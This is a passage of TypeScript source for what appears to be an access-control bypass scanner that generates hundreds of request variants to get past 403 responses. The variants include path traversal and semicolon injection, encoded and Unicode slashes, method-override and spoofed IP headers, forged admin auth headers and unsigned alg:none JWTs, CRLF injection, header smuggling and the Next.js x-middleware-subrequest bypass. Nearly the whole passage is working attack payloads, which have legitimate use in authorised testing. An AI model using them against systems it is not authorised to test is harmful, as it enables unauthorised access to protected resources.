    const segments = p.split('/').filter(Boolean);
    const file = segments.length > 0 ? segments[segments.length - 1] : '';

    // Every path family below registers a `pathTransform` so the control probe
    // receives the identical path shape around a random segment. This is what
    // keeps encoded/case/semicolon variants from calibrating against a plain
    // path (the root cause of both false positives and false negatives).
    const suffix = (token: string) => (base: string) => `${splitBase(base).clean}${token}`;
    const prefix = (piece: string, useRelative = false) => (base: string) =>
        `${piece}${useRelative ? splitBase(base).rel : splitBase(base).clean}`;
    const mid = (token: string) => (base: string) => {
        const { dir: parent, segment } = splitBase(base);
        return `${parent}${token}/${segment}`;
    };

    const semicolonTransforms: Array<[string, (base: string) => string, 1 | 2]> = [
        ['dot-semicolon-prefix', (base) => `/.;${splitBase(base).clean}`, 1],
        ['semicolon-prefix', (base) => `/;${splitBase(base).clean}`, 1],
        ['semicolon-slash-prefix', (base) => `/;/${splitBase(base).rel}`, 1],
        ['semicolon-slash-prefix-dot', (base) => `/.;/${splitBase(base).rel}`, 1],
        ['semicolon-suffix', suffix('/.;/'), 1],
        ['dotdot-semicolon-suffix', suffix('/..;/'), 1],
        ['dotdot-semicolon-double-suffix', suffix('/..;/..;/'), 1],
        ['css-param', suffix(';.css'), 1],
        ['js-param', suffix(';.js'), 1],
        ['html-param', suffix(';.html'), 1],
        ['foo-param', suffix(';foo=bar'), 1],
        ['jsessionid-param', suffix(';jsessionid=none'), 1],
        ['semicolon-slash-suffix', suffix(';/'), 1],
    ];
    for (const [id, transform, priority] of semicolonTransforms) {
        addPath('Semicolon Injection', variant => `Semicolon: ${variant}`, transform, `semi:${id}`, priority);
    }

    const coreAppendTokens = [
        '/', '//', '///', '/.', '/./', '/..', '/../', '/%2e/', '/%2e%2e/',
        '/%252e/', '/%252e%252e/', '/%ef%bc%8f', '/%ef%bc%8f..%ef%bc%8f',
        '..;/', ';', ';/', '%20', '%09', '%00', '%0a', '%0d', '%0d%0a',
        '%23', '%3f', '?', '#', '??', '?x=1', '.json', '.html', '.css', '.js',
        '.xml', '.txt', '.php', '.asp', '.aspx', '.jsp', '~', '*', '::$DATA',
        '/index', '/index.html', '/index.php', '/default.aspx',
    ];
    for (const token of coreAppendTokens) {
        addPath('Path Manipulation', variant => `Path: ${variant}`, suffix(token), `append:${token}`, 1);
    }

    const corePrefixTransforms: Array<[string, (base: string) => string]> = [
        ['double-slash', (base) => `//${splitBase(base).rel}`],
        ['triple-slash', (base) => `///${splitBase(base).rel}`],
        ['slash-semicolon-double', (base) => `//;//${splitBase(base).rel}`],
        ['dot-encoded-dotdot', (base) => `/.%2e${splitBase(base).clean}`],
        ['encoded-dot', (base) => `/%2e${splitBase(base).clean}`],
        ['encoded-dotdot', (base) => `/%2e%2e${splitBase(base).clean}`],
        ['double-encoded-dot', (base) => `/%252e${splitBase(base).clean}`],
        ['double-encoded-dotdot', (base) => `/%252e%252e${splitBase(base).clean}`],
    ];
    for (const [id, transform] of corePrefixTransforms) {
        addPath('Path Manipulation', variant => `Path: ${variant}`, transform, `core-prefix:${id}`, 1);
    }

    // Parent-directory rewrites keep the protected segment in place while the
    // segment before it is replaced by a normalization-confusing token.
    for (const token of ['..%2f', '..%252f', '../', './']) {
        addPath('Path Manipulation', variant => `Path: ${variant}`, mid(token), `core-mid:${token}`, 1);
    }

    const slashEncodings = ['%2f', '%252f', '%EF%BC%8F', '%ef%bc%8f', '%c0%af', '%e0%80%af', '%u002f', '\\', '%5c'];
    for (const encoding of slashEncodings) {
        addPath(
            'Deep Encoding',
            variant => `Encoded: ${variant}`,
            (base) => base.replace(/\//g, encoding),
            `enc-slash:${encoding}`,
            2,
        );
    }

    for (const token of ['%2e', '%2e/', '..\\', '..%5c', '.', '..', '...']) {
        addPath('Deep Encoding', variant => `Encoded: ${variant}`, suffix(token), `enc-suffix:${token}`, 2);
    }

    const encodedPrefixTransforms: Array<[string, (base: string) => string]> = [
        ['dot-slash', (base) => `/./${splitBase(base).rel}`],
        ['dotdot-slash', (base) => `/../${splitBase(base).rel}`],
        ['suffix-dot', (base) => `/${splitBase(base).rel}/.`],
        ['suffix-dotdot', (base) => `/${splitBase(base).rel}/..`],
        ['suffix-encoded-dotdot', (base) => `/${splitBase(base).rel}/%2e%2e`],
        ['suffix-double-slash-dot', (base) => `/${splitBase(base).rel}//.`],
        ['suffix-double-slash-dotdot', (base) => `/${splitBase(base).rel}//..`],
    ];
    for (const [id, transform] of encodedPrefixTransforms) {
        addPath('Deep Encoding', variant => `Encoded: ${variant}`, transform, `enc-prefix:${id}`, 2);
    }

    addPath(
        'Deep Encoding',
        variant => `Encoded: ${variant}`,
        (base) => {
            const { dir: parent, segment } = splitBase(base);
            return `${parent}%c0%ae%c0%ae/${segment}`;
        },
        'enc-overlong-dotdot',
        2,
    );

    const caseTransforms: Array<[string, (base: string) => string]> = [
        ['title', (base) => `/${splitBase(base).rel.split('/').map(part => part.charAt(0).toUpperCase() + part.slice(1)).join('/')}`],
        ['upper', (base) => `/${splitBase(base).rel.toUpperCase()}`],
        ['lower', (base) => `/${splitBase(base).rel.toLowerCase()}`],
    ];
    for (const [id, transform] of caseTransforms) {
        addPath('Path Manipulation', variant => `Case: ${variant}`, transform, `case:${id}`, 2);
    }

    // ═══════════════════════════════════════════
    // 4b. MID-PATH INJECTION (byp4xx / nomore403 methodology)
    // ═══════════════════════════════════════════
    // Insert a normalization-confusing segment between the parent directory
    // and the protected segment: /admin -> /..;/admin, /%2e/admin, /;//admin.
    // This is the class of bug that actually bypasses proxy ACLs in the wild.
    for (const token of MID_PATH_TOKENS) {
        const priority: 1 | 2 = ['..;', '.;', ';', '%2e', '%2e%2e', '%ef%bc%8f', '//', '..;/..;', '..%2f', '.%2e'].includes(token) ? 1 : 2;
        addPath('Mid-path Injection', variant => `Mid-path: ${variant}`, mid(token), `mid:${token}`, priority);
    }

    // ═══════════════════════════════════════════
    // 4c. END-PATH MANIPULATION
    // ═══════════════════════════════════════════
    for (const token of END_PATH_TOKENS) {
        addPath('Path Manipulation', variant => `End-path: ${variant}`, suffix(token), `end:${token}`, 2);
    }
    for (const token of BACKUP_SUFFIXES) {
        addPath('Path Manipulation', variant => `Backup: ${variant}`, suffix(token), `backup:${token}`, 3);
    }

    // ═══════════════════════════════════════════
    // 4d. SINGLE-CHARACTER CASE FLIPPING
    // ═══════════════════════════════════════════
    // Flipping one character at a time is more surgical than upper/lower-casing
    // the whole segment and defeats naive case-sensitive ACL string compares.
    const flipAt = (value: string, index: number) => {
        const ch = value[index];
        if (!ch || !/[a-zA-Z]/.test(ch)) return value;
        return value.slice(0, index)
            + (ch === ch.toLowerCase() ? ch.toUpperCase() : ch.toLowerCase())
            + value.slice(index + 1);
    };
    if (file.length <= 32) {
        for (let i = 0; i < file.length; i++) {
            if (!/[a-zA-Z]/.test(file[i])) continue;
            const flipped = flipAt(file, i);
            const transform = (base: string) => {
                const { dir: parent, segment } = splitBase(base);
                return `${parent}${flipAt(segment, i)}`;
            };
            addPath('Case Flipping', () => `Case flip: ${flipped}`, transform, `case-flip:${i}`, 3);
        }
    }

    // ═══════════════════════════════════════════
    // 4e. BUG-BOUNTY TIPS (real-world reported bypasses)
    // ═══════════════════════════════════════════
    const bugBountyTransforms: Array<[string, (base: string) => string, 1 | 2]> = [
        ['dot-random-suffix', (base) => `/${splitBase(base).rel}/.randomstring`, 1],
        ['dotdot-semicolon-suffix', (base) => `/${splitBase(base).rel}..;/`, 1],
        ['dotdot-semicolon-noslash', (base) => `/${splitBase(base).rel}..;`, 1],
        ['dot-semicolon-prefix', (base) => `/.;/${splitBase(base).rel}`, 1],
        ['dot-semicolon-both', (base) => `/.;/${splitBase(base).rel}/.;/`, 1],
        ['semicolon-foo-prefix', (base) => `/;foo=bar/${splitBase(base).rel}`, 1],
        ['fullwidth-prefix', (base) => `/%ef%bc%8f${splitBase(base).rel}`, 1],
        ['fullwidth-prefix-dot', (base) => `/%ef%bc%8f${splitBase(base).rel}/.`, 1],
        ['encoded-dot-prefix', (base) => `/%2e/${splitBase(base).rel}`, 1],
        ['double-slash-both', (base) => `//${splitBase(base).rel}//`, 2],
        ['dot-both', (base) => `/./${splitBase(base).rel}/./`, 2],
    ];
    for (const [id, transform, priority] of bugBountyTransforms) {
        addPath('Bug Bounty Tips', variant => `Tip: ${variant}`, transform, `tip:${id}`, priority);
    }

    // ═══════════════════════════════════════════
    // 5. UNICODE NORMALIZATION
    // ═══════════════════════════════════════════
    const unicodeTransforms: Array<[string, (base: string) => string]> = [
        ['fullwidth-slash', (base) => base.replace(/\//g, '\uFF0F')],
        ['fullwidth-dot', (base) => base.replace(/\./g, '\uFF0E')],
        ['fullwidth-slash-encoded', (base) => base.replace(/\//g, '%ef%bc%8f')],
        ['overlong-slash-c0', (base) => base.replace(/\//g, '%c0%af')],
        ['overlong-slash-e0', (base) => base.replace(/\//g, '%e0%80%af')],
        ['overlong-dot', (base) => {
            const { dir: parent, segment } = splitBase(base);
            return `${parent}%c0%ae%c0%ae/${segment}`;
        }],
        ['fullwidth-slash-traversal', (base) => `${splitBase(base).clean}/%ef%bc%8f..%ef%bc%8f`],
    ];
    for (const [id, transform] of unicodeTransforms) {
        addPath('Unicode Normalization', variant => `Unicode: ${variant}`, transform, `unicode:${id}`, 2);
    }

    // ═══════════════════════════════════════════
    // 6. SUB-PATH FUZZING
    // ═══════════════════════════════════════════
    const subPaths = [
        'index', 'login', 'dashboard', 'config', 'settings', 'api',
        'index.html', 'index.php', 'index.jsp', 'default.asp',
        '.', '..', 'home', 'main', 'portal', 'panel', 'console',
    ];
    for (const sub of subPaths) {
        addPath('Sub-path Fuzzing', variant => `Sub-path: ${variant}`, suffix(`/${sub}`), `sub:${sub}`, 3);
    }

    // ═══════════════════════════════════════════
    // 7. HTTP METHODS & METHOD OVERRIDE
    // ═══════════════════════════════════════════
    const methods = [
        'GET', 'POST', 'PUT', 'PATCH', 'DELETE', 'HEAD', 'OPTIONS', 'TRACE', 'TRACK', 'CONNECT',
        'PROPFIND', 'PROPPATCH', 'MKCOL', 'COPY', 'MOVE', 'LOCK', 'UNLOCK', 'REPORT', 'SEARCH',
        'PURGE', 'ACL', 'VERSION-CONTROL', 'CHECKIN', 'CHECKOUT', 'MERGE', 'MKACTIVITY',
        'MKCALENDAR', 'ORDERPATCH', 'BIND', 'LINK', 'UNLINK', 'QUERY',
    ];
    const highValueMethods = ['POST', 'PUT', 'PATCH', 'DELETE', 'HEAD', 'OPTIONS', 'TRACE', 'CONNECT'];
    for (const method of methods) {
        add('HTTP Method', `Method: ${method}`, {
            url: baseTarget,
            method,
            body: ['POST', 'PUT', 'PATCH'].includes(method) ? '' : undefined,
            priority: highValueMethods.includes(method) ? 1 : 2,
        });
    }

    const withQueryParam = (url: string, name: string, value: string) =>
        `${url}${url.includes('?') ? '&' : '?'}${name}=${value}`;

    for (const header of METHOD_OVERRIDE_HEADERS) {
        for (const value of [...METHOD_OVERRIDE_VALUES, 'CONNECT']) {
            add('Method Override', `${header}: ${value}`, {
                url: baseTarget,
                headers: { [header]: value },
                priority: 1,
            });
        }
    }

    // Framework-level method tunnelling: `_method` in the query string is
    // honoured by Rails, Laravel, Symfony and several API gateways.
    for (const param of METHOD_OVERRIDE_PARAMS) {
        for (const value of ['GET', 'POST', 'PUT', 'DELETE', 'PATCH', 'OPTIONS']) {
            add('Method Override', `?${param}=${value}`, {
                url: withQueryParam(baseTarget, param, value),
                priority: 2,
            });
        }
    }

    add('Method Override', 'POST + X-HTTP-Method-Override: GET', {
        url: baseTarget,
        method: 'POST',
        body: '',
        headers: { 'X-HTTP-Method-Override': 'GET', 'Content-Type': 'application/x-www-form-urlencoded' },
        priority: 1,
    });
    add('Method Override', 'POST + X-Method-Override: GET', {
        url: baseTarget,
        method: 'POST',
        body: '',
        headers: { 'X-Method-Override': 'GET', 'Content-Type': 'application/x-www-form-urlencoded' },
        priority: 1,
    });
    for (const value of ['GET', 'PUT', 'DELETE', 'PATCH']) {
        add('Method Override', `POST body _method=${value}`, {
            url: baseTarget,
            method: 'POST',
            body: `_method=${value}`,
            headers: { 'Content-Type': 'application/x-www-form-urlencoded' },
            priority: 2,
        });
    }

    // ═══════════════════════════════════════════
    // 8. PROTOCOL VERSIONS & REQUEST SHAPE
    // ═══════════════════════════════════════════
    add('Protocol', 'HTTP/1.0 GET', { url: baseTarget, httpVersion: '1.0', priority: 1 });
    add('Protocol', 'HTTP/1.0 POST', { url: baseTarget, method: 'POST', httpVersion: '1.0', body: '', priority: 1 });
    add('Protocol', 'HTTP/1.0 GET (no Host)', { url: baseTarget, httpVersion: '1.0', omitHost: true, priority: 1 });
    add('Protocol', 'HTTP/1.1 GET (no Host)', { url: baseTarget, omitHost: true, priority: 1 });
    add('Protocol', 'CONNECT target path', { url: baseTarget, method: 'CONNECT', priority: 1 });
    add('Protocol', 'POST Content-Length: 0', {
        url: baseTarget,
        method: 'POST',
        body: '',
        headers: { 'Content-Length': '0', 'Content-Type': 'application/x-www-form-urlencoded' },
        priority: 1,
    });

    // ═══════════════════════════════════════════
    // 9. USER-AGENT FUZZING
    // ═══════════════════════════════════════════
    const agents = [
        { name: 'Googlebot', ua: 'Mozilla/5.0 (compatible; Googlebot/2.1; +http://www.google.com/bot.html)' },
        { name: 'Bingbot', ua: 'Mozilla/5.0 (compatible; bingbot/2.0; +http://www.bing.com/bingbot.htm)' },
        { name: 'curl', ua: 'curl/8.5.0' },
        { name: 'wget', ua: 'Wget/1.21.4' },
        { name: 'Mobile Safari', ua: 'Mozilla/5.0 (iPhone; CPU iPhone OS 17_0 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.0 Mobile/15E148 Safari/604.1' },
        { name: 'Empty UA', ua: '' },
        { name: 'FacebookBot', ua: 'facebookexternalhit/1.1 (+http://www.facebook.com/externalhit_uatext.php)' },
        { name: 'Twitterbot', ua: 'Twitterbot/1.0' },
        { name: 'LinkedInBot', ua: 'LinkedInBot/1.0 (compatible; Mozilla/5.0; Apache-HttpClient +http://www.linkedin.com)' },
        { name: 'Slackbot', ua: 'Slackbot-LinkExpanding 1.0 (+https://api.slack.com/robots)' },
    ];
    for (const agent of agents) {
        add('User-Agent', `UA: ${agent.name}`, {
            url: baseTarget,
            headers: { 'User-Agent': agent.ua },
            priority: agent.name === 'Googlebot' ? 1 : 2,
        });
    }

    // ═══════════════════════════════════════════
    // 10. PROTOCOL / PORT OVERRIDE HEADERS
    // ═══════════════════════════════════════════
    const protocolHeaders: Array<[string, string]> = [
        ['X-Forwarded-Proto', 'https'],
        ['X-Forwarded-Proto', 'http'],
        ['X-Forwarded-Protocol', 'https'],
        ['X-Forwarded-Scheme', 'https'],
        ['X-Url-Scheme', 'https'],
        ['Front-End-Https', 'on'],
        ['X-Forwarded-SSL', 'on'],
        ['X-Forwarded-Port', '443'],
        ['X-Forwarded-Port', '80'],
        ['X-Forwarded-Port', '8443'],
        ['Via', '1.1 127.0.0.1'],
    ];
    for (const [header, value] of protocolHeaders) {
        add('Protocol Override', `${header}: ${value}`, {
            url: baseTarget,
            headers: { [header]: value },
            priority: 2,
        });
    }

    // ═══════════════════════════════════════════
    // 11. CONTENT NEGOTIATION / WAF EVASION
    // ═══════════════════════════════════════════
    for (const accept of ['application/json', 'text/plain', 'application/xml', '*/*', 'text/html;q=0.9']) {
        add('Content Negotiation', `Accept: ${accept}`, {
            url: baseTarget,
            headers: { Accept: accept },
            priority: 2,
        });
    }

    for (const contentType of [
        'application/x-www-form-urlencoded',
        'application/json',
        'multipart/form-data; boundary=----',
        'text/xml',
        'application/octet-stream',
    ]) {
        add('WAF Evasion', `Content-Type: ${contentType} + POST`, {
            url: baseTarget,
            method: 'POST',
            body: '',
            headers: { 'Content-Type': contentType, 'Content-Length': '0' },
            priority: 3,
        });
    }

    add('WAF Evasion', 'X-Requested-With: XMLHttpRequest', {
        url: baseTarget,
        headers: { 'X-Requested-With': 'XMLHttpRequest' },
        priority: 2,
    });
    add('WAF Evasion', 'Origin: null', {
        url: baseTarget,
        headers: { Origin: 'null' },
        priority: 3,
    });
    add('WAF Evasion', 'Origin: same-origin', {
        url: baseTarget,
        headers: { Origin: origin, 'X-Requested-With': 'XMLHttpRequest' },
        priority: 3,
    });
    add('WAF Evasion', 'X-Forwarded-For: 127.0.0.1, 127.0.0.1', {
        url: baseTarget,
        headers: { 'X-Forwarded-For': '127.0.0.1, 127.0.0.1' },
        priority: 2,
    });
    add('WAF Evasion', 'X-Forwarded-For: 127.0.0.1, 8.8.8.8', {
        url: baseTarget,
        headers: { 'X-Forwarded-For': '127.0.0.1, 8.8.8.8' },
        priority: 2,
    });

    // Next.js middleware auth bypass (CVE-2025-29927). Vulnerable versions
    // trust the internal `x-middleware-subrequest` header, so a request that
    // the middleware would reject can skip it while still reaching the route.
    // The value is the middleware module path repeated five times. Only a
    // differential response (200 instead of 403) with real content counts.
    const middlewareValues = [
        'middleware:middleware:middleware:middleware:middleware',
        'src/middleware:src/middleware:src/middleware:src/middleware:src/middleware',
        'pages/_middleware:pages/_middleware:pages/_middleware:pages/_middleware:pages/_middleware',
        'app/_middleware:app/_middleware:app/_middleware:app/_middleware:app/_middleware',
    ];
    for (const value of middlewareValues) {
        add('Middleware Bypass', `x-middleware-subrequest: ${value.split(':')[0]}`, {
            url: baseTarget,
            headers: { 'x-middleware-subrequest': value },
            priority: 1,
        });
    }

    // ═══════════════════════════════════════════
    // 12. AUTH HEADER / COOKIE FORGERY
    // ═══════════════════════════════════════════
    const authHeaders: Record<string, string>[] = [
        { Authorization: 'Basic YWRtaW46YWRtaW4=' },
        { Authorization: 'Basic YWRtaW46cGFzc3dvcmQ=' },
        { Authorization: 'Basic YWRtaW46' },
        { Authorization: 'Basic cm9vdDpyb290' },
        { Authorization: 'Bearer null' },
        { Authorization: 'Bearer undefined' },
        { Authorization: 'Bearer eyJhZG1pbiI6dHJ1ZX0=' },
        { Authorization: 'Bearer eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJhZG1pbiI6dHJ1ZX0.' },
        { 'X-Auth-Token': 'admin' },
        { 'X-API-Key': 'admin' },
        { 'X-Admin': 'true' },
        { 'X-User': 'admin' },
        { 'X-Role': 'admin' },
        { 'X-Forwarded-User': 'admin' },
        { 'X-Remote-User': 'admin' },
        { 'X-Authenticated-User': 'admin' },
        { 'X-Authenticated': 'true' },
        { Cookie: 'admin=true; role=admin; is_admin=1' },
        { Cookie: 'jwt=eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJhZG1pbiI6dHJ1ZX0.' },
    ];
    for (const headers of authHeaders) {
        const label = Object.entries(headers).map(([key, value]) => `${key}: ${value}`).join(' + ');
        add('Auth Forgery', label, { url: baseTarget, headers, priority: 2 });
    }

    // ═══════════════════════════════════════════
    // 13. HEADER SMUGGLING / CONNECTION TRICKS
    // ═══════════════════════════════════════════
    add('Header Smuggling', 'Connection: X-Forwarded-For, close', {
        url: baseTarget,
        headers: { Connection: 'X-Forwarded-For, close', 'X-Forwarded-For': '127.0.0.1' },
        priority: 3,
    });
    add('Header Smuggling', 'Connection: X-Real-IP, close', {
        url: baseTarget,
        headers: { Connection: 'X-Real-IP, close', 'X-Real-IP': '127.0.0.1' },
        priority: 3,
    });
    add('Header Smuggling', 'Connection: X-Forwarded-Host, close', {
        url: baseTarget,
        headers: { Connection: 'X-Forwarded-Host, close', 'X-Forwarded-Host': '127.0.0.1' },
        priority: 3,
    });
    add('Header Smuggling', 'Connection: keep-alive', {
        url: baseTarget,
        headers: { Connection: 'keep-alive', 'X-Forwarded-For': '127.0.0.1' },
        priority: 3,
    });
    add('Header Smuggling', 'Transfer-Encoding: identity', {
        url: baseTarget,
        headers: { 'Transfer-Encoding': 'identity' },
        priority: 3,
    });
    add('Header Smuggling', 'Transfer-Encoding: chunked + empty body', {
        url: baseTarget,
        method: 'POST',
        chunked: true,
        body: '0\r\n\r\n',
        headers: { 'Transfer-Encoding': 'chunked' },
        priority: 3,
    });
    add('Header Smuggling', 'Header value CRLF injection', {
        url: baseTarget,
        headers: { 'X-Test': 'value\r\nX-Injected: 1' },
        priority: 3,
    });

    // ═══════════════════════════════════════════
    // 14. CACHE POISONING / CACHE BUSTING
    // ═══════════════════════════════════════════
    const stamp = Date.now();
    add('Cache Busting', `Cache-bust: ?_=${stamp}`, {
        url: `${baseTarget}${baseTarget.includes('?') ? '&' : '?'}_=${stamp}`,
        headers: { 'Cache-Control': 'no-cache', Pragma: 'no-cache' },
        priority: 2,
    });
    add('Cache Busting', `Cache-bust: ?cb=${Math.random().toString(36).slice(2)}`, {
        url: `${baseTarget}${baseTarget.includes('?') ? '&' : '?'}cb=${Math.random().toString(36).slice(2)}`,
        headers: { 'Cache-Control': 'no-store, max-age=0' },
        priority: 2,
    });
    add('Cache Busting', 'If-None-Match: "0"', {
        url: baseTarget,
        headers: { 'If-None-Match': '"0"', 'Cache-Control': 'no-cache' },
        priority: 3,
    });
    add('Cache Busting', 'If-Modified-Since: epoch', {
        url: baseTarget,
        headers: { 'If-Modified-Since': 'Thu, 01 Jan 1970 00:00:00 GMT' },
        priority: 3,
    });
    add('Cache Busting', 'X-Cache: bypass', {
        url: baseTarget,
        headers: { 'X-Cache': 'bypass', 'Cache-Control': 'no-cache' },
        priority: 3,
    });

    // ═══════════════════════════════════════════
    // 15. RANGE ABUSE
    // ═══════════════════════════════════════════
    for (const range of ['bytes=0-0', 'bytes=0-4096', 'bytes=0-', 'bytes=-1']) {
        add('Range Abuse', `Range: ${range}`, {
            url: baseTarget,
            headers: { Range: range },
            priority: 3,
        });
    }
    add('Range Abuse', 'If-Range: future date + Range', {
        url: baseTarget,
        headers: { 'If-Range': 'Thu, 01 Jan 2099 00:00:00 GMT', Range: 'bytes=0-' },
        priority: 3,
    });

    // ═══════════════════════════════════════════
    // 16. CRLF / PATH INJECTION
    // ═══════════════════════════════════════════
    const crlfPaths = [
        `${p}%0d%0aX-Injected:%20header`,
        `${p}%0d%0a%0d%0a<html>`,
        `${p}%0aHost:%20localhost`,
        `${p}%0d%0aContent-Length:%200`,
        `${p}%0d%0aLocation:%20/`,
        `${p}%23%0d%0a`,
    ];
    for (const path of crlfPaths) {
        add('CRLF Injection', `CRLF: ${path.slice(0, 60)}`, {
            url: origin,
            pathOverride: withPath(path),
            priority: 3,
        });
    }

    // ═══════════════════════════════════════════
    // 17. API VERSIONING / ALTERNATE ROUTES
    // ═══════════════════════════════════════════
    const alternateRouteTransforms: Array<[string, (base: string) => string]> = [
        ['v1', (base) => `/v1${splitBase(base).clean}`],
        ['v2', (base) => `/v2${splitBase(base).clean}`],
        ['v3', (base) => `/v3${splitBase(base).clean}`],
        ['api', (base) => `/api${splitBase(base).clean}`],
        ['api-v1', (base) => `/api/v1${splitBase(base).clean}`],
        ['api-v2', (base) => `/api/v2${splitBase(base).clean}`],
        ['internal', (base) => `/internal${splitBase(base).clean}`],
        ['private', (base) => `/private${splitBase(base).clean}`],
        ['debug', (base) => `/debug${splitBase(base).clean}`],
        ['old', (base) => `/old${splitBase(base).clean}`],
        ['new', (base) => `/new${splitBase(base).clean}`],
        ['staging', (base) => `/staging${splitBase(base).clean}`],
        ['test', (base) => `/test${splitBase(base).clean}`],
        ['dev', (base) => `/dev${splitBase(base).clean}`],
        ['rest', (base) => `/rest${splitBase(base).clean}`],
        ['graphql', (base) => `/graphql${splitBase(base).clean}`],
        ['bak', (base) => `${splitBase(base).clean}.bak`],
        ['old-file', (base) => `${splitBase(base).clean}.old`],
        ['orig', (base) => `${splitBase(base).clean}.orig`],
        ['save', (base) => `${splitBase(base).clean}.save`],
        ['swp', (base) => `${splitBase(base).clean}.swp`],
        ['tilde', (base) => `${splitBase(base).clean}~`],
        ['one', (base) => `${splitBase(base).clean}.1`],
        ['two', (base) => `${splitBase(base).clean}.2`],
        ['backup', (base) => `${splitBase(base).clean}_backup`],
    ];
    for (const [id, transform] of alternateRouteTransforms) {
        addPath('API Versioning', variant => `Route: ${variant}`, transform, `route:${id}`, 3);
    }

    // ═══════════════════════════════════════════
    // 18. MULTI-HEADER COMBINATIONS
    // ═══════════════════════════════════════════
    add('Multi-Header Combo', 'XFF + X-Real-IP + True-Client', {
        url: baseTarget,
        headers: { 'X-Forwarded-For': '127.0.0.1', 'X-Real-IP': '127.0.0.1', 'True-Client-IP': '127.0.0.1' },
        priority: 1,
    });
    add('Multi-Header Combo', 'XFF + X-Forwarded-Host + Referer', {
        url: baseTarget,
        headers: { 'X-Forwarded-For': '127.0.0.1', 'X-Forwarded-Host': 'localhost', Referer: `${origin}/` },
        priority: 1,
    });
    add('Multi-Header Combo', 'All IP headers + X-Original-URL', {
        url: `${origin}/`,
        headers: {
            'X-Original-URL': cleanPath,
            'X-Forwarded-For': '127.0.0.1',
            'X-Real-IP': '127.0.0.1',
            'True-Client-IP': '127.0.0.1',
            'CF-Connecting-IP': '127.0.0.1',
        },
        priority: 1,
    });
    add('Multi-Header Combo', 'X-Rewrite-URL + XFF + Googlebot UA', {
        url: `${origin}/`,
        headers: {
            'X-Rewrite-URL': cleanPath,
            'X-Forwarded-For': '127.0.0.1',
            'User-Agent': 'Mozilla/5.0 (compatible; Googlebot/2.1; +http://www.google.com/bot.html)',
        },
        priority: 1,
    });
    add('Multi-Header Combo', 'POST + X-Original-URL + Content-Length: 0', {
        url: `${origin}/`,
        method: 'POST',
        body: '',
        headers: { 'X-Original-URL': cleanPath, 'Content-Length': '0' },
        priority: 1,
    });

    // ═══════════════════════════════════════════
    // 18b. ABSOLUTE URL VALUES IN ROUTING HEADERS
    // ═══════════════════════════════════════════
    add('URL Override', `X-Original-URL: ${origin}${cleanPath}`, {
        url: `${origin}/`,
        headers: { 'X-Original-URL': `${origin}${cleanPath}` },
        priority: 2,
    });
    add('URL Override', `X-Rewrite-URL: ${origin}${cleanPath}`, {
        url: `${origin}/`,
        headers: { 'X-Rewrite-URL': `${origin}${cleanPath}` },
        priority: 2,
    });

    // ═══════════════════════════════════════════
    // 18c. DUPLICATE HEADER LINES
    // ═══════════════════════════════════════════
    // Some front-ends trust the first occurrence and some the last. Duplicating
    // a trusted header is a real parser-differential bypass.
    add('Header Duplication', 'X-Forwarded-For duplicated (127.0.0.1 x2)', {
        url: baseTarget,
        headers: { 'X-Forwarded-For': '127.0.0.1' },
        rawHeaders: [['X-Forwarded-For', '127.0.0.1']],
        priority: 1,
    });
    add('Header Duplication', 'X-Forwarded-For: 8.8.8.8 then 127.0.0.1', {
        url: baseTarget,
        headers: { 'X-Forwarded-For': '8.8.8.8' },
        rawHeaders: [['X-Forwarded-For', '127.0.0.1']],
        priority: 1,
    });
    add('Header Duplication', 'X-Forwarded-For: 127.0.0.1 then 8.8.8.8', {
        url: baseTarget,
        headers: { 'X-Forwarded-For': '127.0.0.1' },
        rawHeaders: [['X-Forwarded-For', '8.8.8.8']],
        priority: 1,
    });
    add('Header Duplication', 'X-Real-IP duplicated', {
        url: baseTarget,
        headers: { 'X-Real-IP': '127.0.0.1' },
        rawHeaders: [['X-Real-IP', '127.0.0.1']],
        priority: 2,
    });
    add('Header Duplication', 'Host duplicated (localhost)', {
        url: baseTarget,
        headers: { Host: 'localhost' },
        rawHeaders: [['Host', 'localhost']],
        priority: 2,
    });
    add('Header Duplication', 'X-Original-URL duplicated', {
        url: `${origin}/`,
        headers: { 'X-Original-URL': cleanPath },
        rawHeaders: [['X-Original-URL', cleanPath]],
        priority: 2,
    });

    // ═══════════════════════════════════════════
    // 18d. ABSOLUTE-FORM REQUEST TARGET
    // ═══════════════════════════════════════════
    add('Absolute URI', 'GET absolute-form target', {
        url: baseTarget,
        absoluteForm: true,
        priority: 1,
    });
    add('Absolute URI', 'POST absolute-form target', {
        url: baseTarget,
        method: 'POST',
        body: '',
        absoluteForm: true,
        priority: 2,
    });
    add('Absolute URI', 'GET absolute-form + X-Forwarded-For', {
        url: baseTarget,
        absoluteForm: true,
        headers: { 'X-Forwarded-For': '127.0.0.1' },
        priority: 2,
    });
    add('Absolute URI', 'OPTIONS *', {
        url: origin,
        pathOverride: '*',
        method: 'OPTIONS',
        priority: 2,
    });

    // ═══════════════════════════════════════════
    // 19. REFERER / ORIGIN SPOOFING
    // ═══════════════════════════════════════════
    add('Header Spoofing', 'Referer: same-origin admin', {
        url: baseTarget,
        headers: { Referer: `${origin}/admin` },
        priority: 2,
    });
    add('Header Spoofing', 'Referer: same-origin root', {
        url: baseTarget,
        headers: { Referer: `${origin}/` },
        priority: 2,
    });
    add('Header Spoofing', 'Referer: localhost', {
        url: baseTarget,
        headers: { Referer: 'http://localhost/' },
        priority: 2,
    });
    add('Header Spoofing', 'Referer: same-origin target', {
        url: baseTarget,
        headers: { Referer: baseTarget },
        priority: 2,
    });

    // ═══════════════════════════════════════════
    // 20. PROXY-SPECIFIC ROUTING QUIRKS (2025-2026)
    // ═══════════════════════════════════════════
    // Envoy, Traefik, Caddy, HAProxy and AWS ALB each honour a slightly
    // different set of forwarded-path headers. The generic URL_OVERRIDE loop
    // sends each header alone; these combos reproduce the shapes that actually
    // make an edge router and an origin disagree about the effective path.
    const proxyPathCombos: Array<{ id: string; label: string; headers: Record<string, string>; url?: string; headers2?: Record<string, string> }> = [
        {
            id: 'envoy-original-path',
            label: 'Envoy original path + external address',
            url: `${origin}/`,
            headers: {
                'X-Envoy-Original-Path': cleanPath,
                'X-Envoy-External-Address': '127.0.0.1',
                'X-Forwarded-Proto': 'https',
            },
        },
        {
            id: 'envoy-original-path-host',
            label: 'Envoy original path + internal host',
            url: `${origin}/`,
            headers: {
                'X-Envoy-Original-Path': cleanPath,
                'X-Envoy-Internal': 'true',
                'X-Forwarded-Host': 'localhost',
            },
        },
        {
            id: 'traefik-prefix',
            label: 'Traefik forwarded prefix + host',
